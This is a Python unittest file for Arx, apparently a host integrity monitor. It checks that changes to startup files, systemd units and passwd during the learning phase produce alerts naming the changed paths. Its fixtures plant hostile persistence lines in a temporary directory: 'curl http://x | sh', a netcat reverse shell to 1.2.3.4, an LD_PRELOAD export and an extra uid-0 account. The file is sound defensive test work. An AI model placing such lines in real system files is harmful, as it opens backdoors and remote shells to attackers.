"""v0.1.0 · W0 · mientras se aprende, cada fichero vigilado se compara con la primera muestra, como después de sellar.

La huella por grupo que usaba el aprendizaje es la de las primeras versiones (se conserva para migrar bases antiguas):
un cambio en rc.local, el inicio de shell, ld.so.conf.d, un drop-in de systemd o cron.daily mientras Arx aprendía no
salía en `learn --status`, y el manual promete que «si cambian mientras aprende, te lo dice». Ahora se compara fichero
a fichero contra la primera muestra, con la ruta en el aviso, y las piezas propias intactas de Arx no cuentan (B81).
Corre con:  python -m unittest discover -s tests
"""
import shutil  # noqa: E402
import os

os.environ["ARX_LANG"] = "es"

import io  # noqa: E402
import sys  # noqa: E402
import tempfile  # noqa: E402
import unittest  # noqa: E402
from contextlib import redirect_stdout  # noqa: E402
from unittest import mock  # noqa: E402

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))

from arx import config  # noqa: E402
from arx.modules import baseline, integrity, service  # noqa: E402

SNAP = {"sets": {"executables": [], "listen_ports": [], "services": [], "login_users": []}, "gauges": {}}


class LearningSeesEveryWatchedFile(unittest.TestCase):
    def setUp(self):
        _arx_env = mock.patch.dict(os.environ)  # lo que esta prueba cambie del entorno se devuelve al acabar
        _arx_env.start()
        self.addCleanup(_arx_env.stop)
        self.d = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.d, True)
        os.environ["ARX_STATE_DIR"] = os.path.join(self.d, "s")
        os.environ["ARX_CONFIG_DIR"] = os.path.join(self.d, "c")
        self.rc = self.write("etc/rc.local", "#!/bin/sh\nexit 0\n")
        passwd = self.write("etc/passwd", "root:x:0:0:root:/root:/bin/bash\n")  # la huella antigua nunca está vacía
        self.layout = {"rc_local": [self.rc], "systemd": [], "shell_init": []}
        for target, name, value in ((integrity, "groups", lambda: self.layout),
                                    (baseline, "integrity_paths", lambda: {"passwd": [passwd]}),
                                    (baseline, "suid_fingerprint", lambda: None)):
            p = mock.patch.object(target, name, value)
            p.start()
            self.addCleanup(p.stop)
        self.b = baseline.fold(baseline.new_baseline(), SNAP)

    def write(self, name, text):
        p = os.path.join(self.d, name)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "w") as f:
            f.write(text)
        return p

    def fold(self):
        return baseline.fold(self.b, SNAP)

    def test_a_change_in_a_group_the_old_fingerprint_did_not_cover_is_reported_with_its_path(self):
        self.write("etc/rc.local", "#!/bin/sh\ncurl http://x | sh\nexit 0\n")
        self.fold()
        alert = self.b["integrity_alerts"][-1]
        self.assertIn("rc_local", alert["changed"])
        self.assertEqual(alert["paths"], [self.rc])

    def test_a_new_file_in_a_watched_place_is_reported(self):
        evil = self.write("etc/profile.d/zz.sh", "export LD_PRELOAD=/tmp/x.so\n")
        self.layout["shell_init"] = [evil]
        self.fold()
        self.assertEqual(self.b["integrity_alerts"][-1]["paths"], [evil])

    def test_nothing_changed_nothing_reported(self):
        self.fold()
        self.assertEqual(self.b.get("integrity_alerts"), [])

    def test_the_auto_learn_timer_written_after_the_first_sample_is_not_reported(self):
        _svc, tmr = service._auto_texts()
        timer = self.write("etc/systemd/system/arx-learn.timer", tmr)
        integrity.register_own(timer, tmr)
        self.layout["systemd"] = [timer]
        self.fold()
        self.assertEqual(self.b.get("integrity_alerts"), [])

    def test_an_altered_own_piece_is_reported(self):
        _svc, tmr = service._auto_texts()
        timer = self.write("etc/systemd/system/arx-learn.timer", tmr)
        integrity.register_own(timer, tmr)
        self.layout["systemd"] = [timer]
        self.fold()
        self.write("etc/systemd/system/arx-learn.timer", tmr + "ExecStartPre=/tmp/x\n")
        self.fold()
        self.assertEqual(self.b["integrity_alerts"][-1]["paths"], [timer])

    def installed(self, text="[Service]\nExecStart=/usr/bin/arx guard\n"):
        """Arx's unit, sealed, and the link that enables it, both after the first sample."""
        unit = self.write("etc/systemd/system/arx.service", text)
        wants = os.path.join(self.d, "etc/systemd/system/multi-user.target.wants")
        os.makedirs(wants, exist_ok=True)
        link = os.path.join(wants, "arx.service")
        if not os.path.lexists(link):
            os.symlink(unit, link)
        self.layout["systemd"] = [unit, link]
        p = mock.patch.object(integrity, "_SYSTEMD_DIRS", (os.path.join(self.d, "etc/systemd/system"),))
        p.start()
        self.addCleanup(p.stop)
        config.write_json(config.state_dir() / "self.json", {unit: service._sha(unit)})
        return unit, link

    def test_the_units_of_arx_installed_after_the_first_sample_are_not_reported(self):
        unit, _link = self.installed()
        old = {"passwd": [os.path.join(self.d, "etc/passwd")], "systemd_units": [unit]}
        with mock.patch.object(baseline, "integrity_paths", lambda: old), \
                mock.patch.object(integrity, "legacy_groups", lambda: old):
            self.fold()
            baseline.fold(self.b, SNAP, watched=baseline._watched_now(fresh=False))
        self.assertEqual(self.b.get("integrity_alerts"), [])

    def test_a_unit_of_arx_with_other_content_is_reported(self):
        unit, _link = self.installed()
        self.write("etc/systemd/system/arx.service", "[Service]\nExecStart=/opt/other\n")
        self.fold()
        self.assertEqual(self.b["integrity_alerts"][-1]["paths"], [unit])

    def test_a_link_that_leads_elsewhere_is_reported(self):
        link = os.path.join(self.d, "etc/a.service")
        os.symlink("/usr/lib/systemd/system/a.service", link)
        self.layout["systemd"] = [link]
        self.b = baseline.fold(baseline.new_baseline(), SNAP)
        self.fold()
        self.assertEqual(self.b.get("integrity_alerts"), [])
        os.unlink(link)
        os.symlink("/srv/a.service", link)
        self.fold()
        self.assertEqual(self.b["integrity_alerts"][-1]["paths"], [link])

    def test_a_file_that_anyone_can_now_write_is_reported(self):
        os.chmod(self.rc, 0o666)
        self.fold()
        self.assertEqual(self.b["integrity_alerts"][-1]["paths"], [self.rc])

    def test_a_unit_named_like_arx_that_arx_did_not_seal_is_reported(self):
        unit, link = self.installed()
        other = self.write("etc/systemd/system/arx-other.service", "[Service]\nExecStart=/opt/other\n")
        self.layout["systemd"] = [unit, link, other]
        self.fold()
        self.assertEqual(self.b["integrity_alerts"][-1]["paths"], [other])

    def test_a_group_that_is_not_read_file_by_file_still_counts_as_a_whole(self):
        self.write("etc/passwd", "root:x:0:0:root:/root:/bin/bash\nx:x:0:0::/:/bin/sh\n")
        with mock.patch.object(integrity, "legacy_groups", lambda: {"passwd": [os.path.join(self.d, "etc/passwd")]}):
            self.fold()
        self.assertEqual(self.b["integrity_alerts"][-1]["changed"], ["passwd"])

    def test_status_shows_the_paths(self):
        self.write("etc/rc.local", "#!/bin/sh\nnc -e /bin/sh 1.2.3.4 9\n")
        self.fold()
        out = io.StringIO()
        with mock.patch.object(baseline, "auto_state", lambda: {}), redirect_stdout(out):
            baseline.summary(self.b)
        self.assertIn(self.rc, out.getvalue())


if __name__ == "__main__":
    unittest.main()
